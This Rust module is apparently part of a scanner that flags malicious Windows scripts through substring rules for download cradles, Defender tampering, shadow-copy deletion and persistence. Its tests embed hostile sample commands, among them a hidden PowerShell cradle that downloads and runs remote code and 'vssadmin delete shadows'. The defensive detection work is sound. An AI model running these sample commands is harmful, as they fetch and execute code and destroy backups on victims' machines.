//! Script content analysis for .ps1/.bat/.cmd/.vbs/.js/.jse/.wsf/.hta files.
//! Pure content rules (AMSI-style pattern set): every hit is an explainable
//! indicator with points, consumed by the heuristic scorer. Scripts are never
//! executed — bytes are only inspected.

use crate::heuristics::Finding;

pub fn is_script_file(file_name: &str) -> bool {
    let lower = file_name.to_ascii_lowercase();
    [
        ".ps1", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh", ".hta", ".scr",
    ]
    .iter()
    .any(|e| lower.ends_with(e))
}

fn contains_ci(haystack: &str, needle: &str) -> bool {
    haystack.to_lowercase().contains(&needle.to_lowercase())
}

/// Longest run of base64-alphabet characters — encoded payloads hide in these.
fn longest_b64_run(text: &str) -> usize {
    let mut best = 0usize;
    let mut cur = 0usize;
    for c in text.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

/// Analyse script bytes; returns explainable findings (indicator, points).
pub fn analyse_script(bytes: &[u8], _file_name: &str) -> Vec<Finding> {
    // Scripts may be UTF-16 (common for .ps1 droppers); decode lossily both ways.
    let utf8 = String::from_utf8_lossy(bytes).into_owned();
    let utf16: String = if bytes.len() >= 2 && bytes.len().is_multiple_of(2) {
        let units: Vec<u16> = bytes
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| u16::from_le_bytes(*c))
            .collect();
        String::from_utf16_lossy(&units)
    } else {
        String::new()
    };
    // Analyse BOTH decodings and merge: picking one decoding by heuristic
    // misfires (e.g. a short UTF-16 script whose lossy UTF-8 form is longer).
    // Rules are pure substring checks, so running them on both is safe.
    let mut out: Vec<Finding> = Vec::new();
    for text in [&utf8, &utf16] {
        if text.is_empty() {
            continue;
        }
        let part = analyse_text(text);
        for f in part {
            if !out.iter().any(|e| e.indicator == f.indicator) {
                out.push(f);
            }
        }
    }
    out
}

fn analyse_text(text: &str) -> Vec<Finding> {
    let t = text;
    let mut out: Vec<Finding> = Vec::new();
    let mut add = |cond: bool, name: &str, pts: u32| {
        if cond {
            out.push(Finding {
                indicator: name.into(),
                points: pts,
            });
        }
    };
    add(
        contains_ci(t, "-encodedcommand") || contains_ci(t, " -enc ") || contains_ci(t, "-e "),
        "powershell_encoded_command_flag",
        25,
    );
    add(
        longest_b64_run(t) >= 200,
        "long_base64_blob_possible_encoded_payload",
        20,
    );
    add(
        contains_ci(t, "invoke-expression") || contains_ci(t, "iex ") || contains_ci(t, "iex("),
        "dynamic_code_execution_iex",
        25,
    );
    add(
        contains_ci(t, "downloadstring")
            || contains_ci(t, "downloaddata")
            || contains_ci(t, "net.webclient"),
        "download_cradle_webclient",
        30,
    );
    add(
        contains_ci(t, "invoke-webrequest")
            && (contains_ci(t, "| iex")
                || contains_ci(t, "|iex")
                || contains_ci(t, "invoke-expression")),
        "download_cradle_piped_to_iex",
        35,
    );
    add(
        contains_ci(t, "start-bitstransfer") || contains_ci(t, "bitsadmin"),
        "bitsadmin_transfer",
        15,
    );
    add(
        contains_ci(t, "certutil") && (contains_ci(t, "-urlcache") || contains_ci(t, "-decode")),
        "certutil_download_or_decode",
        20,
    );
    add(
        contains_ci(t, "-windowstyle hidden")
            || contains_ci(t, "-w hidden")
            || contains_ci(t, "windowstyle,hidden"),
        "hidden_window_execution",
        15,
    );
    add(
        contains_ci(t, "-executionpolicy bypass")
            || contains_ci(t, "-exec bypass")
            || contains_ci(t, "-ep bypass"),
        "execution_policy_bypass",
        15,
    );
    add(
        contains_ci(t, "currentversion\\run") || contains_ci(t, "currentversion/run"),
        "persistence_registry_run_key",
        25,
    );
    add(
        contains_ci(t, "schtasks") && contains_ci(t, "/create"),
        "persistence_scheduled_task_creation",
        20,
    );
    add(
        contains_ci(t, "wmic") && contains_ci(t, "process call create"),
        "wmi_process_creation",
        20,
    );
    add(
        contains_ci(t, "vssadmin") && contains_ci(t, "delete"),
        "shadow_copy_deletion",
        35,
    );
    add(
        contains_ci(t, "bcdedit") && contains_ci(t, "recoveryenabled no"),
        "recovery_disable_bcdedit",
        30,
    );
    add(
        contains_ci(t, "add-mppreference") && contains_ci(t, "exclusion"),
        "defender_exclusion_tampering",
        35,
    );
    add(
        contains_ci(t, "set-mppreference") && contains_ci(t, "disable"),
        "defender_disable_attempt",
        35,
    );
    add(
        contains_ci(t, "virtualalloc") || contains_ci(t, "virtualprotect"),
        "script_memory_allocation_apis",
        15,
    );
    add(
        contains_ci(t, "frombase64string"),
        "base64_decode_of_payload",
        15,
    );
    add(
        contains_ci(t, "rundll32") && contains_ci(t, "javascript:"),
        "rundll32_javascript_scheme",
        25,
    );
    add(
        contains_ci(t, "mshta") && (contains_ci(t, "http") || contains_ci(t, "vbscript:")),
        "mshta_remote_or_inline_script",
        25,
    );
    add(
        contains_ci(t, "activexobject") && contains_ci(t, "wscript.shell"),
        "script_shell_object_execution",
        10,
    );
    add(
        contains_ci(t, "reg add") && contains_ci(t, "\\run"),
        "persistence_reg_add_run_key",
        25,
    );
    add(
        contains_ci(t, "netsh") && contains_ci(t, "firewall") && contains_ci(t, "disable"),
        "firewall_disable_attempt",
        20,
    );
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn names(findings: &[Finding]) -> Vec<&str> {
        findings.iter().map(|f| f.indicator.as_str()).collect()
    }
    #[test]
    fn benign_script_scores_nothing() {
        let f = analyse_script(
            b"Write-Host 'backup starting'\nCopy-Item a.txt b.txt",
            "backup.ps1",
        );
        assert!(f.is_empty(), "unexpected findings: {:?}", names(&f));
    }
    #[test]
    fn download_cradle_flagged() {
        let f = analyse_script(
            b"powershell -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/y')\"",
            "drop.ps1",
        );
        let n = names(&f);
        assert!(n.contains(&"download_cradle_webclient"));
        assert!(n.contains(&"hidden_window_execution"));
        assert!(n.contains(&"execution_policy_bypass"));
        assert!(n.contains(&"dynamic_code_execution_iex"));
    }
    #[test]
    fn utf16_encoded_script_flagged() {
        let text = "vssadmin delete shadows /all /quiet";
        let mut bytes = Vec::new();
        for u in text.encode_utf16() {
            bytes.extend_from_slice(&u.to_le_bytes());
        }
        let f = analyse_script(&bytes, "x.ps1");
        assert!(names(&f).contains(&"shadow_copy_deletion"));
    }
    #[test]
    fn defender_tamper_flagged() {
        let f = analyse_script(b"Add-MpPreference -ExclusionPath C:\\Temp", "t.ps1");
        assert!(names(&f).contains(&"defender_exclusion_tampering"));
    }
    #[test]
    fn script_extension_detection() {
        assert!(is_script_file("a.PS1"));
        assert!(is_script_file("a.hta"));
        assert!(!is_script_file("a.txt"));
        assert!(!is_script_file("a.exe"));
    }
}
